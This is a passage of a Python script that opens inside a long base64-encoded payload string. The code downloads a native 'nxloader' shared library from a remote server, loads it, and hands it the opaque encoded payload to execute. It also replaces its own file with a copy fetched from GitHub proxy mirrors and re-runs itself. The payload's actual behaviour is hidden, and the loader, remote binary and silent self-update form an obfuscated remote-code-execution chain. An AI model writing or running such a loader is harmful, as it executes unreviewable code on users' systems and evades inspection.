3MG9aRTdxQVVsTEU2Wi9wKzgvdnUzcnNtMlY2aWxCazI0SUNMNC9sNTFGZWFYYnFoOW4rR0xBcW9HeVpobGZVZktvR0g1K1ZaQllXeDROUVRjTGVCMzJhQXZMd3RZalVWNTBJTzZ5eWpzdXJHNGtDM3B2Qm96Q3FrckZhdGVHOVlpaTM1VWc1SSsxdFhPRmtsSk9kNGttblJLMVplc3JXbUJKQ3B5NjFFNExRUCtabGFtUi80QkpIOFE4UWlCakNIRmU3R1FBR3FEc2R1ZVUzbjBxNjhEQ2lQeHg4VGgyT1piajk5WnFVekxIWmtvWmJGUG9yenpaWlRhdkx1Z09QZEZOYVJpWDJFWHo5bDA5Y1p5V05MVEJHK2N5VHNPdGo4eGVrQWlodmR0S1JjeFNqTk13a3ZIWjRnZmo5NkZQRXdWZXduOGREZnJMeS9zWm54cHRyWEs0ZjIwOWRnK0ZYeUx0d0tyZktWblY4SHY2UThERU1aSkw3V0NEUWlPWHVsaUNEdmtsajk1Q29lQzNMOUpQOEYrZzl3bU01bFpucHF0R0dZNHYwZERYZ3pxQmRhYUxXTmdDOEthMHR1UVoxY1Y1K0J4enNOSzJuY2xDMWR5eFNmK2JYRmpNak5hanZMaUhSUVM3cE9BL1I2QnFzbFQxMUt0OWFYYVY0dzYwekpkV21sMmYwSUttbExXZTVGT29aNG5BYkRDZkJFYm41c1pONnFNaTZuU25udTJJNWRrMDl3cHQyZ2F5aW5GOEt6V3QvZGJkTUk2Skl6SFlQMDRnNFd0WFJkMjViR09FY3lRRnIrSTVKcEt1ek5GTWk0Tk04Qm9XZUNhS3d6TGxQeGRUaERkRDBlVnM4N0hWc1ZNWVRlakt5SUZZbkNtYkt3SzhMaGdpY2hPVUxod2puMGYzZ0ptbFZrSUd4bXA5dEM1M3pNV00wSXNWcm5YTUFsWjUxNVl3RXdXNmU0K2NuckU5alN5bnZmT1oxWHNib0M5enpQdzNNdWFNdkhTRGlDbnU5dU5zbk1rUkw2US9zeXZuSFNoQlZqdXRRRWJQQnN6VE5mUlpHWW5BcDFhUjRRdTFzaDlJK1Yyd213RG80aWIySDlXdnkxVWtiZjlYUXBtekRYOUZCbkxiNEg0b0lLcHhCeWljdWYrVDc1RHM5TWNJK2EzcThIVDhYM0w5WUpCQW9xK0w3VEdiTnp0bkt1ck5ScVZPVkVXUFpPcXNOTDdyc0drVGYvUE9CeFA5MEtIQkVSTWZlYVRlV3MvdU5vQStvQU9EODFkY0grbG8zM01sMlJqSzQvdTR6MndlYlJaK2RPT2lOVERrV2hrK1VYbW5oeFNoZ0JEZnRST2xFZlNnOGxNUzNwSWg4dndqRThZZm9BMXZpTzJ3N2NoYjdZalpTaGp6ZUJNakdHTjk2ODFteHV3OWhDWko0VGE2VitPUWtQbXd2RnlYRkJtSUNxOXpDYXByTExuajM0Q2dNNTM5NVFwak1Zbk5UeUllRi9MYnJJcHorSXBsVE1IdEo1dkRBZ0RxQ1Bicm41QjVNYzFXZHZ0Ums2azZrNlRFZUFUN1VnZFRjVHNDYjhXcnA1Q242VSsyZVZUSU9tQzhYQzZlNDJlL1UvWUFDY0RnMXlvek9nZ28vNElSb0h2MmdjUmNSUjh1Mmo2TTVjV2hNMThveGI4MENTbXdjN1BKSFYxR2tpN0tjd1J0aVVWcnREZnpSQm4ycWp6MkE3V29lMGxZbDgyUnpjRmhxcUtveGVJZjVhcWo4VlJxSnVJSnVXaGFncEt6cHI2YnpUMzJyLzlJVldvZ1NMVlBManNtMnBrUkhVR3hpeEhjQXMxN0Nzb0ZYMEQxck54MWFoRFI1S3JuMXhRSUV4aEdVNnhwUE9iMmlTMWRHNGJqSzBFaUJsUnhhM0V3TldNaGVLbDhsWGNaT0UrMktUM3U0UzZPZlN6dm92bXlLVzFvV0NiQllxNGtvS3lPNHR3ZzAxUjJBbHYzS3ZBK28weGRCcS9ieldFNTlvV0lxeUdnc3ZRVnp4VkQ3Y0FDdTIrQ1lmcFZEeUNyb04vMlU4dUp1bFh0U0U0YXNwaG44cUpJYytTMTRoQmJpcW5NQVhLcGFJWEp2L25HNklhVWEzR1hYdGw0Zi9rSTdlN2hCS2xQekVqeEpsV3dJMy9WNzRha1M2aE9qakdtM05aOThiY254Wk9JRE04aGk0c2VSQW1TZTFxRE5iV3B5Y2s2TWRNMHUrTnovZDVEOVFPK2hPMFBrNlJuSjFTdUFxMjBqUlJKRVRJSzBqYUNRaWIybld4dXorWWE4QUgvUFVXelFlV1RPOVRzU0g3NzBMVFY2ZjhPWlhmSEZWT2lPV0x4TmRwMVNnVk1QUzcyOGZiSXFZNmxyQytRL1A1VTBaTGhMVmE5cVFqWXBkb2lrbWE3MHBWODQ0dGgwQTlGd0xCWXRkbzNEOGFINGNqa0lMT0VIck1TNEtHWncxMWplOXdvcjZWNDQyenBMbkhseHBBYzB0STJ5QkhuM0pyQXVhSVVQUUNlT05GV0N6b2dSa3FaNHRyOG9mNExZOFZOR1QwV1ExN2xzdzNTVUhtZzFBNE5OTFc3emJWcDNnZ3liVjJnc3hsaUpVb1FsQVJrc25WazhWOUhyR21vT3Q1WDRLc0dXOU5VZDZtSUhYdlJOZjB1VXo0NXdLdE5TVEpLT0lrRmxxQ2wyY090cTFPaSswUUw5UTl4aVdTKzFpcXNaNGFXTEdDTGhzenN1blZycEE1THhzbHJOZzlUQmJDWG45OHhjZFdWbXVZZ3pjSGR6ZW9UZWlOeTlPbU1pOXJFV0ZoUUZEK2psMmdXbGRGdEFyd2I1OTk1Ymtic3BtOUZJTFhwWVQzeVRiR1NiOUdHNy9pZCtEVUM5a0NmdlJSa2lMSTdwVGtGcmRuUVF3UEloVmxud2pWOGM4emYzcU40T0txVGppZUJYLytBdE5WNUFqVDJZZ2dERmJpSnk0Sy80S0xqQkVuOFFlV2tlbGYvbTlxbEtBbHRtKzFNN2l0VGEvUGtZcjFwZ3FIOC9PaDlXUUJYMFY4Y0VRS2VkeE5Wd2xLOTZnL2VTRGpWQzg3RGphQWY5KzZCUDB5VDRmN0xocjBSblJQQXF6SFVOWkdSY3NYWENja3JUcUJpVDBLSzArZnNFUm8yUXEzT0ZxaGlrQlZrODRuTG8zbUdzZjhBUks1MzQ5c1lmOE1hL3drQTRualMwd0ZVZHhtMGwyb0tUL2RjVm1KcjZBYm1NREl3cXkyZXdUUnNqTzhRR1o0NnlaN3FzcmZ5aUtGSGs4QXBQb3Nvai9QUkxmTStUWmZkRENZVDAxUlRMQWtzeDhDUjRpRkVhWDcvbDJJa0pNSVFmMXl5dWM1MUd0aVFGcXEwbkE0TEs2OG5GWXpMcGtoS3NJOVgvZmM1a09YL3c1NFMxdHczRVgvRXFLZitCM1hTSGo2L1JobXBwTVYyRE40VFlETmEyZGpIQ1llYUZYai9qQnRabkhORzhaY0hzaklPZmlWM0xYL3ExV3JQc1RDM3BJRHlUR20zWU9qZ1lQZmlJNG1KeTM2a2dBaTBYS0ZacWZsaXpxVS8vTHl2a2hjdDdIMHlYcjBpMFlSMmJMQnZPa041VWsxYTl2anBYaitEWFI4OXRSVXU3ZXROQTFudnc1NGNFcUFGTEJ1cVVGYjBqaitFWlFqMERUQVdtY3ladEtCbXJwNmhaMExwa2xQekgrQ2NySHBFSEpybkNGKyt5S0JhRk5YVkJ0ZHlYcUhkOUVmNXl0UlA0QnE2WkpsSERlcForSGU2S0RlN1Rzb1ROVEpqUDd2QlBtTkd3SFZqb2JyMjcxcHV2TFF5MmZXRnZYRTUwS0ZRaE5kNEZ0eEJtZFVWRmdBYXhFMFF5cmZyNC9tc3Mrc1lxQjF4MmoydmgzNTBON3pwQkkraVVqYlpvUmhiRFB0djFoSTdqR3kyUTNXamNTa1NuclR0TTRwSXdQYWtMRncyczU4aEIvUWV1UjM4cGxEa3AxMmhkVGRNVEJHNjlDck5ZRkxiQ3hkTmxhS2wySS9ZbjBEekpnK1dUMDhqZ1FQczFJbGFYb1dqVk94QW1IWDBjcFFHc3B3UjZIK2ZkUG9BR3ErK1UwNHM5LzVOL29pWTFnVzBweGVISU92L0tsdHlHa2VuOGN1a29FcXF2TUV2OWhVZWk1Z2dZMzRySjA1NGtLNWxjOFRWU21wS3d5NkNMaHRXQXFpS2JLOFUwenlLcHhZWVl0U2U0QjNDWUNOYWxnSkRwbGNxZGF4VVIwN1NRNlJ0Y3lwZjNaZWQ5ai83dEx0aXlrbnFMWTRhdFdEdzFwd1JrQTY1dXBmcVNYTnY4dHNmSHhBNDMxTlJxMk00TGxhUERxemRVclhTRFo3ZUp2WWVCTVVkczJXVE4zMnZwdWxEUXpkV1FxUmsxN2taekw5S2tPT2pRZlAwV3djY1BoWWh2blhTaE5SZGFmS1ROQk5aRXcwTHcvNUlHNmQySHgrTGdoc3ovaVhqL1RmSXBuTWJQR3pid1B6eFQyLzgxUjFodVFsaHZEV1F3U0lYQU5jS29XYVNub2J1cG9iRENDQXR0RklGU3F2L004b0lWaEtkWFdkZnFnNFFtUnlSb1loWW51ZmIwbE9mdHRVMzF2U3M2VndmcW52NlRlclhieUJiOG8wNytrUGxhVDMrNUM2aEJYVjZhbWdUaHg4alN5QXV6YndVbGFUVndQNTNXSUlwdm9EQ0NXbVlTUldkWTU3KzNDdFc2bjh4aUFpaHpUYzY4akJQY0FISDgxeDFUaEFxNUwySkRRODB2dkF5STN6YytKOXFuZVRNVVlpYi96OXdIelVQamp0TlhLVm94ZVFCT0ZZWXpqcU9HUGZWak9mWEhIU0dmYW1wRmRIVEpYUjMvZ3Qvb1VqOS9hdy9Bb2k3WmpQTVBNL0M2eDd4QVZBa1ZzWENxbkh6N2tQWWNEdXBsVDVOTW5kbXFjT1gycmhTTFF6ME9BK1NwcFJudDRjQ2Q0L01wUXYrdHlDVFh4N21jT0w5dVVUTWIvMzhQQUs0bkVXWmxWVjZtNkJCYmkyZmE2c3g3RjFJcHpLN1paVytZaXpKaURBcW5CK1FDZlNjVTM1WW9wSzFyY0UwR2t4L09idTh1ZmczU0svVzVrOW1YSTdCT3cwYnVDbVZRQlY0cWFZQkZsSnJ3OUNQS3NtZU9qUk1obnZ2bWV0TFlRT0dlL3hHTW1OVXRqMTdMVGpIL1JqZFRNUkFTV1NBQzdBR0Q1R0F1ZlIzbjIxU0hOblU1R21DR1ZzcEM3TkRUcy94SEkrY0tvNE9CQUZuUERPamNhUzdxbnZDRk9vb2RreTRkY3VpTFBaYlJBcm9BOE41VkZhcW1rRW1DNmxOWDcyM0szUjB6WWxFRm5nU2M0S1BDWXNWYWM5QTdaMjBZWlYwSGptMG1Ec2Z2WlltV21VWCs5NG81RXJlUE1oamI5L1pvZS9UVmoxU0VHS3VhNnJ1RmpJNW1pUGZzcWE4WVFubUFTeS9iaE50Wm9rSjJUOUU1bGlsV0s1UDN0ZTNnOXBmRzVQNXZPSmtoRFh6UmhoaEl2d1Z1dDREWU5HZkpzNGlNb0h0aUZyeUFXbkIzdmtEbXl5YUVFVW1aSVdjOU1hRCtsM25GTjBNU0FOczBYdHBZWEZaTUhZMTBoWE44dU1FQnpPdjZKV0doeWVkbDlZYmVHZE9CK09SSGtRam5Ob0hHT2tCYTc0MVkwRFE1L21JZW1ZZHVma2VtSVZMaDRFUWlBQmFiUnVOSTg3dkhMeldSZVNxRlBJYXUrTUhaMktrOU4xVUJpOGdqRzkvWHg1UWJxYWt4R3BtMldRbmVTU2YzYmpqUHZsRTVkanRMekdpWE9LTjYvOUVRanRvOVpjZ2xzVnBnc3g2T1BDUy9abHU3MTVaQitZREEvbEh1dkFMWkVQUWlaZGUzcVZMTFFBbHErajhBK2JIT2NnNmQzSFpFcFVFNlhLWXR1Z3c4UDVKendySHVOZTNWdG9NelVyNnV6U3haL2xaWXJURDNzSWpYcVBxK1hBZEVuOVMxMFRjenpHYkRielUxMlJKbkh2SUNHTnlGMEJDbW9YQ0hpT3o2TkZFYjZjenZkVUp1enJjRUszeTJMTUpyMVIzT0U1ZWR5cTJLMTE2YWI0cklncUhyTkwxRmErUlFSMUpIUjBOOTZGWEN6cHozcnJzc0RMTE40MmMyWTA5Y0VhNTdQNGJPVEt5MndhbDBscEFWb2tId1RTUFZPUldrWS9TRHhGeG4vYkxVZStBR09icjNWMlBtQnFtNTJZZEg2MTBkZjhFMUlUN1haU2dqenpHVkxlcDlrWkpJQ2tXeVo1VEliREEvRUtkMG5ITmhGUnF1Rm1EYnBvbXc2SlFoWXRsclpGVXI4bHNySGk1RkFoSUIrVXFXa1orcnZRVVlzVmlRYmhqYWc0TSthQllZSFBCUlRnSnpEZStTYW5kdXpVd01sR1Q0ak5zM1IxVkdvaDJ4Tk91Sy9QQWJtdGZSMlNLdkZBWWtFMkptRUhBbFcrcnVucXowZ21QTlZKVUVjMGJpQnhyNGh0QTVtblhPbjQ1bVFnanhDN0NvcDkxdUlsanRlZzVkY0xuRXcwT29ibnd3Y1MrOTZqT3dQTS9DeVRxRjd6NnpSMmhnNFNvcHJxSW5xLzNyZTRPQU1IcVpjRXlTU05WNDlNRS9aSTk0Y0JKODVFUzNXWmpSTUZLN2JuNkNlNHM0ektEUCtBeC9LaThUUGFnZzdlYXp4OXBLeHJ2eHpsajJmd1hxdXYwVmdvMXZxUElJM2pUZStWMVdoS3RueCswSklhNXhEU0xjc0FGeUU4ZEZtWW9DVyt3M3Y0eFNSRVFQdkl3bnJKNmxYbGFSdnc5YnhBQkRtQXZlcFNkZkpEYTBER2dybnZpYkQ5cTBSN3NVMXdTdkxnNlV3aXlrUzR5cUdOYnpSV0o4ektiWU9pMXhxQVRVd0JKMWdzSDZDT1VvdCtHUS8vUjlhZ096S3BEdVE1cDhRV1R6VkEwK1QxT2k4NHI0Uy9venRsY0ZqMXhxUDhvdUNNcThHRDZhSmY2d3E5M0FNZEI4aDEzcXRvbmpDQzhUWldwUDcrb3NzaHFybDJpcHczd3JyaTlzbDlVbFc5RUM0M3BXZUl0emlXNDJLWENLa3crSDFWd01VeFlnRVNsZno5Z1hiQkxPNEVHNXpuRGRUM1dYaWc4ZmlJUFBrVDBrZjJrTkRHSGlwSTVHUHoreTRKd1cyaVlmTHVsUlBhRk9QN3FxaURFVk1reUNmeEsrWWFLend3MDRNMDZzS3VMOEFNRm4zN3BpQms1Q3Uzc1F3UU1PVjR3dVB1enpmelRTN3RtaGZsTkYyMytTeWkrZWtrSnFDNEZxYmVvdkFwUCtabktQcWw0Z2FiTzhwZXpJZE9hbGZZWnNBdTY4Q3pITVNyR0JISzRKTzdvVmp4QWVtYy9TQUIwSW92ZGx3UEF2Z2s2c3YwM0F4SEE1akg2R0pUb0JVV3Zxb0FQMlpWY1dtbUJvZ0srckoxRVlIOGQ1V2gvbWp5b1A1VzUvR3NhZTVrSmxOT0pPK1NIL3cvZFAzK2luK3RBMlplWXowdXV3c3pVMHAxZm5TR1VSbUNjdUxFeHR3VmZpQUhMekxjS0Jtb2ZWM0JINC9NdldZSmw3RUtTWnQ4dG5oUDFmY1FDSEEzY1hWYnJFOXhWMlh1ZHZOM2MvbHBFOFRQdzdKYk1QZnVHaGR0UWk0YlhpK0VBd0svUlgyd2EySFhWZlU2RDFDdzFDQzIzd1ZTbnI1STZoWnlMdEg4UEhKWUNaOVZLbXl5MTNxZ3Y3T256WXhIanpiVWhhczdyNUZZdWdIRGJWTnUxa29qS2JsZ291Uld0UlY3ZndTa01uRi9HbWhieFVTYW96U1E1WUxDWXRSVlU5NTlBYkNabmpRRURtcGRqb3l1V3FOYjNCVDU1LzBZb2lZU3p3NVQzbjRBK00rMklLanlNa3JVbVNrd3dSUzFuQVUvYkxMRlE3UnkyT3N2QlFHaDZwejlwVEcxMlpQMCtMZjJhS2pwK3NpNmVLMzhMbUhYWVhFNWFyb3U3bXlaY1laSkZJNURKRlcvR1BLMEZIWTdKaDdhZVdTeU11RXB3Vlh4MHFSUEo0V1dtK2s4YlhQWTZhVXdaQUx4WWxGa1NJODdDOVhQQkZoRXFDaWM2L0dzc0pjbVdMbGtLRWU0QjZRcHN5a3dFVXRoaUh2RHk3RitLRjdLVktLRCtCdldLeEhET0Q4aFJsMUNuRGRVSEhCa2lBY0c3VE43NVhHWStBNVlVeVZCSlFTWmRBcjRORDI0a1JrR2hHZjIwTDV2V2k3UzI2YXBnVGJiNC9pU0poSVpZeGZvSGhtSUFMeXUvR3Z2K05RS1FNeFd5Z3JVeDBsbDhydHFLc2k0VmE3bEh0em5UM1pGYjBLMWFnd3U5UEtXRGtiMCtKNmZuZFdlYktyMnVXT3VGbUg5azdicDEwbXRmSE9jeitkdmxBNWFKdnpFMFJ2cXhweEVUbVJuSVRIOGgvYVIyeTN5Nkx3cCtYaWRObEVCcUlZQm9DZUtsUE5iTzhwUVNHdENZb2hkUFVZazFCZ0M0RnRTc2FoNEd1V2ZHRm9OZVVwTzlOOTVmZ0gzVGF2S1FvaUVEdzUybDRzNXRZSUM2R2JLNnpRbHBNQmlab2E2SGFJYnhRaitiQmkwb2F6dG9WUHc0Qmt5aUVyd1JlV2RHZU1KZWx0RkgvR255YTJhcEFWc21Ybkp5NUhCcEFNckF5N2dIbjlLT3E1VjgzWTZsMGc5KzRxL0ZLV2lvWFhDRmFpZXhaSkNla3BpcWI1UFk0ZnJRcHNnd25DcDg0VzBoMnkxcjZ1SURiZVZJZk4vY25YVjlMTjFCVG9BMWFxeHRwL2dPNW9QZ0JvOGE2SzNXVlNoQWtVVkRINWRScTRuUU11OSthcnlJQVJUNjVjRXhaMDdRNC9uRzBSaWk4NzVlSmVFNHlPVmhhOW9mcVBxdVRzM05UakVXeStJVFM2ZENDb0xSUVVLZjlxVnMybzB3VDVLVEVQZ29HODdSeDRPZzZ5NXMzbmJpZHhOOWlJWGx0STl0VzdIUFdPVGRsU0RVcExJZW1tZkVuclFRODhaOUR3T05scmlBL2xRRmlyc3RCajhvOTlQbUJkQWlkM1kwMS9wdFlRV1RJNktDdU5QL2plVmRLZ2F6WEZMc25CSlhqNnNDOC9aRFhoY01qNDFJUldhZ2lJQjczb1Z4endGcVltdk9UUVZiVnpsQTZaa0pVUUs2N0piZDgybHhJYjJXS2d3aWpwYkFMelZ6Y0Q2TktLMytvTEpwblpZYjcrTEFjRVJzNmVURUY5cllqajhNMVZEMmNSR2VTUmpGZDBzSUd5cVRlSjdnZmtncmF2cUl3TGRYS0QyQmtoRWZUaGRlSGRKa2FCSDhabGVYT1VYNWd0MXYzNnN1Qm5wZG9UZ3dzZ1A2NnZTZkdndTMxVUNPemFLd1h3UWNwUWRDYzFFOE9Kd2hoVVIzUHlLbjRNZ0RTWEoxdmp1YnBXL0t3ckdJZnBpS3V2ZFIyeitzNThqUDJtK0txYnpaeGxuTWlQOWxqcnFhZlVDaFVubS8wekdaZU9OWlZTN2s2M1BEb1QzdFhwZlRLNEd3RzgzZjJGekZ3bW5KL3ZQNU1MSk1mbE4rbDZ1Qnp4ck90S3VxOGxmQUJHYTlJd1FSenluRmRiN01pRHlkY0FFbFl6L0hZNVBZVFI2Q215WklGWG5iVUkxZ0xnMzNSOE9VYTVkc0dTZW90QUV4Zk5iaW5ZS2loaG8vQXFsR2I5NHViMTlSbkpzUE1NU3FwK0FhUDA3WC9na0VYcStPTzFIczBJQkpuYnpWOEpwQVlsUHlVTUhmcGk2Q0pFTUZSWVJ0dE1wWktSdmFGQWxrTkRUUmRqbGwwN09mZDdSaE9zKzdGcDJDT0RzTWZveSt5eDVwUHJLQTRMU1QrNGJBL3cwdmFySUlWNGZ6VkR4T0FpeW5WMjErZzFlUVJOY1N2OVFnT05OUDJTRTllYms0T2FPVVRQOEljMzZqQ2dvVWExdzBKRmJEMThFTGd2TitBRlNIR1FCYkU1S2RuVWgvKzJ4a1J2eW1BMnB6eDNjdVozdGg1d3ZRcDVMLytCUlNHTzhXQm9xSEVVSWdIV3VkWVhSUjlPVGE0WEozVGMwZnQ0SnM5a0tMMTc4MjFMTUZDc25UQnEwT2dYVHJEMDhBR0VXTFpIZGN5QzE5V1V2R3V6bUVXa1F4QXNvOG5kdU1qdWc4UFdSd2I5L0I5dnl6VURVUHMybXpuL2VzYzh2QncvYUpSZGRMcWNKYW1tNzNRQ3ZnTUpvOUtJdmpmUDZVM1RjeTJ5QWxrODlTa1AxWGEzV0Nqa3A2SFY2MnVCVEJvaExJWlRFaXE1a2ZyeUVUaktLMTVZOS9MQVE1Qi9IcTMxQWViaFZyTlIrMndpcmN4bUk4MHF6TnhBYXNZWFZRZHRaT3JXM1R6R1REdGVJaldxcmpvSXBsZTZKSkZUZjdOR1FKY3dRaUVyOU9GMnFuN3ozeUpqbmxkWmd3Sm12SkdUREVzNnJxWVp1Y3IyYXZPK25KUmhwRlpQellHV0NYZGs5T0R2YTU1ZlVkWXpsUlpMVHByT2d4NE4zbXd2dGhNQTJtdlhEM0RkeEN4amhvb1ZQeUxkVWZvcXRBQ010WjRTMUhES0VqSlk1akJ3VWpsM1RUOFRsV0RDTm5lTllBQ2FxOU9RZWpMOUdyNWlaZXQ2U1EzVHBIcGUwV2ZSRnRYc1gvNnJHcTl3WFVHU1hDUmNpL0VwclMrQ3dIM1I2Sm5HVTh2MlhUN0kzclNrVFpzT0VOSUw4PQ=="
    })
    SUPPORTED_PYTHON_VERSIONS: Set[int] = field(default_factory=lambda: {10, 11, 12})
    SUPPORTED_OS: str = "Linux"
    SUPPORTED_ARCHITECTURES: Set[str] = field(default_factory=lambda: {'x86_64', 'aarch64', 'armv8', 'armv7l'})

    def download_url(self) -> str:
        return self.DOWNLOAD_URL

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(levelname)s - %(message)s',
    datefmt='%Y-%m-%d %H:%M:%S'
)
logger = logging.getLogger(__name__)

REPO_MIRRORS = (
    "https://raw.githubusercontent.com/{repo}/{branch}/{path}",
    "https://cdn.jsdelivr.net/gh/{repo}@{branch}/{path}",
    "https://ghfast.top/https://raw.githubusercontent.com/{repo}/{branch}/{path}",
    "https://gh-proxy.com/https://raw.githubusercontent.com/{repo}/{branch}/{path}",
    "https://ghproxy.net/https://raw.githubusercontent.com/{repo}/{branch}/{path}",
)

def _load_so(path):
    import importlib.util
    sys.modules.pop('nxloader', None)
    spec = importlib.util.spec_from_file_location('nxloader', path)
    mod = importlib.util.module_from_spec(spec)
    sys.modules['nxloader'] = mod
    spec.loader.exec_module(mod)
    return mod

def handle_errors(func: Callable) -> Callable:
    @wraps(func)
    async def wrapper(*args, **kwargs):
        try:
            return await func(*args, **kwargs)
        except Exception:
            logger.error("脚本无法正常运行，请检测更换环境")
            sys.exit(1)
    return wrapper

def get_linux_distro() -> Tuple[str, str]:
    try:
        with open('/etc/os-release') as f:
            info = {k: v.strip('"') for line in f if '=' in line for k, v in [line.strip().split('=', 1)]}
            return info.get('NAME', 'Unknown'), info.get('VERSION_ID', '')
    except FileNotFoundError:
        return "Not Linux", ""

class EnvironmentChecker:
    def __init__(self, config: Config):
        self.config = config

    @handle_errors
    async def check_system(self) -> Optional[Dict[str, str]]:
        v = sys.version_info
        os_type = platform.system()
        arch = platform.machine()

        system_info = {
            "python_version": f"{v.major}.{v.minor}.{v.micro}",
            "os_type": os_type,
            "architecture": arch
        }
        logger.info(
            f"系统信息: Python版本={system_info['python_version']}, "
            f"操作系统={system_info['os_type']}, 处理器架构={system_info['architecture']}"
        )

        if v.minor not in self.config.SUPPORTED_PYTHON_VERSIONS:
            logger.error("脚本无法正常运行，请检测更换环境")
            return None

        if os_type != self.config.SUPPORTED_OS:
            logger.error("脚本无法正常运行，请检测更换环境")
            return None

        if arch not in self.config.SUPPORTED_ARCHITECTURES:
            logger.error("脚本无法正常运行，请检测更换环境")
            return None

        if arch in {'armv8', 'armv7l'}:
            logger.info("ARMv7, ARMv8请自行尝试")

        return system_info

class FileManager:
    def __init__(self, config: Config):
        self.config = config

    def get_so_filename(self, py_minor_version: int, cpu_info: str) -> str:
        base_name = "nxloader"
        if cpu_info in ['aarch64', 'armv8']:
            arch = 'aarch64'
        elif cpu_info == 'x86_64':
            arch = cpu_info
        elif 'armv7' in cpu_info:
            arch = 'armv7'
        else:
            raise ValueError(f"不支持的CPU架构: {cpu_info}")

        distro, _ = get_linux_distro()
        if "alpine" in distro.lower():
            return f"{base_name}_3{py_minor_version}_{arch}_musl.so"
        return f"{base_name}_3{py_minor_version}_{arch}.so"

    @handle_errors
    async def download_file(self, filename: str, target: str = 'nxloader.so') -> bool:
        url = f"{self.config.download_url()}/{filename}"
        logger.info(f"开始下载固定 so: {url}")

        def _fetch():
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=60) as r:
                if r.status != 200:
                    raise RuntimeError(f"HTTP {r.status}")
                return r.read()

        try:
            data = await asyncio.get_running_loop().run_in_executor(None, _fetch)
        except Exception:
            logger.error("脚本无法正常运行，请检测更换环境")
            try:
                if os.path.exists(target):
                    os.remove(target)
            except Exception:
                pass
            return False
        with open(target, 'wb') as f:
            f.write(data)
        logger.info(f"so 下载完成: {target}")
        return True

    async def fetch_repo_script(self, repo: str, path: str):
        qp = urllib.parse.quote(path)
        loop = asyncio.get_running_loop()
        for tpl in REPO_MIRRORS:
            url = tpl.replace("{repo}", repo).replace("{branch}", "main").replace("{path}", qp)
            def _get(u=url):
                req = urllib.request.Request(u, headers={"User-Agent": "Mozilla/5.0"})
                with urllib.request.urlopen(req, timeout=5) as r:
                    return r.read()
            try:
                data = await loop.run_in_executor(None, _get)
            except Exception:
                continue
            if data and b"CODE_PAYLOADS" in data:
                return data
        return None

    async def remote_fingerprint(self, filename: str):
        url = f"{self.config.download_url()}/{filename}"

        def _head():
            req = urllib.request.Request(
                url, method='HEAD', headers={"User-Agent": "Mozilla/5.0"})
            with urllib.request.urlopen(req, timeout=30) as r:
                return {
                    'etag': (r.headers.get('Etag') or '').strip(),
                    'size': (r.headers.get('Content-Length') or '').strip(),
                }

        try:
            fp = await asyncio.get_running_loop().run_in_executor(None, _head)
        except Exception:
            return None
        return fp if fp.get('etag') else None

@handle_errors
async def execute_code(config: Config):
    import nxloader
    py_version_str = nxloader.get_python_version()
    loader_version = nxloader.version
    logging.info(f"当前loaderV2版本: {loader_version}")
    if hasattr(nxloader, "set_script"):
        nxloader.set_script(config.SCRIPT_NAME)
    code_to_run = (config.CODE_PAYLOADS.get(py_version_str)
                   or config.CODE_PAYLOADS.get("3.0"))
    if not code_to_run:
        logger.error("脚本无法正常运行，请检测更换环境")
        return
    loop = asyncio.get_running_loop()
    result = await loop.run_in_executor(
        None, lambda: nxloader.main(code_to_run, config.FUNCTION_NAME))
    if hasattr(result, '__await__'):
        await result
    logging.info("代码执行完毕")

ETAG_FILE = '.nxloader.etag'

def _read_etag(path: str) -> str:
    try:
        with open(path, 'r', encoding='utf-8') as f:
            return f.read().strip()
    except Exception:
        return ''

def _write_etag(path: str, etag: str) -> None:
    try:
        with open(path, 'w', encoding='utf-8') as f:
            f.write(etag)
    except Exception:
        pass

def _load_local(path: str) -> bool:
    try:
        _load_so(path)
        return True
    except Exception:
        return False

async def ensure_loader(config, file_manager) -> bool:
    local = 'nxloader.so'
    local_ok = os.path.exists(local)
    cached_etag = _read_etag(ETAG_FILE)

    filename = file_manager.get_so_filename(sys.version_info.minor, platform.machine())
    remote = await file_manager.remote_fingerprint(filename)

    if remote is None:
        if local_ok and _load_local(local):
            logger.info("无法获取远端版本，继续使用本地 loader")
            return True
        logger.error("脚本无法正常运行，请检测更换环境")
        return False

    etag = str(remote.get('etag') or '')
    if local_ok and cached_etag and etag and cached_etag == etag:
        if _load_local(local):
            logger.info(f"loader 已是最新（etag {etag[:12]}）")
            return True
        logger.info("本地 loader 不可用，准备重新下载")

    tmp = f".nxloader_{os.getpid()}.so"
    if not await file_manager.download_file(filename, tmp):
        if local_ok and _load_local(local):
            logger.info("下载失败，继续使用本地 loader")
            return True
        return False

    try:
        os.replace(tmp, local)
    except Exception:
        pass
    _write_etag(ETAG_FILE, etag)

    target = local if os.path.exists(local) else tmp
    try:
        mod = _load_so(target)
    except Exception:
        logger.error("脚本无法正常运行，请检测更换环境")
        return False
    logger.info(f"loader 已更新: {getattr(mod, 'version', '?')}")
    return True

SCRIPT_SHA_FILE = '.script.sha'


async def ensure_script(config, file_manager) -> bool:
    if os.environ.get("NX_SELFUPD") == "1":
        return True
    repo = (getattr(config, "REPO", "") or "").strip()
    sf = (getattr(config, "SCRIPT_FILE", "") or "").strip()
    if not repo or not sf or sf.startswith("__") or "/" in sf:
        return True

    remote = await file_manager.fetch_repo_script(repo, sf)
    if not remote:
        return True

    txt = remote.decode("utf-8", "replace")
    m = re.search(r'SRC_HASH: str = "([0-9a-f]{8,})"', txt)
    remote_fp = m.group(1) if m else ""
    local_fp = (getattr(config, "SRC_HASH", "") or "").strip()
    if remote_fp and local_fp and remote_fp == local_fp:
        return True

    def _norm(b):
        return b.replace(b"\r\n", b"\n").replace(b"\r", b"\n").strip()

    remote_sha = hashlib.sha256(_norm(remote)).hexdigest()
    if _read_etag(SCRIPT_SHA_FILE) == remote_sha:
        return True

    cur = os.path.abspath(sys.argv[0])
    try:
        with open(cur, "rb") as f:
            local = f.read()
    except Exception:
        return True
    if _norm(remote) == _norm(local):
        _write_etag(SCRIPT_SHA_FILE, remote_sha)
        return True

    if "CODE_PAYLOADS" not in txt or f'"{config.SCRIPT_NAME}"' not in txt:
        return True
    try:
        compile(txt, "<remote>", "exec")
    except Exception:
        return True

    try:
        with open(cur + ".bak", "wb") as f:
            f.write(local)
        with open(cur, "wb") as f:
            f.write(remote)
        _write_etag(SCRIPT_SHA_FILE, remote_sha)
    except Exception:
        return True

    logger.info("检测到远端脚本更新，已替换为最新版本，重新执行")
    env = dict(os.environ)
    env["NX_SELFUPD"] = "1"
    try:
        os.execve(sys.executable, [sys.executable, cur], env)
    except Exception:
        return True
    return True


@handle_errors
async def main():
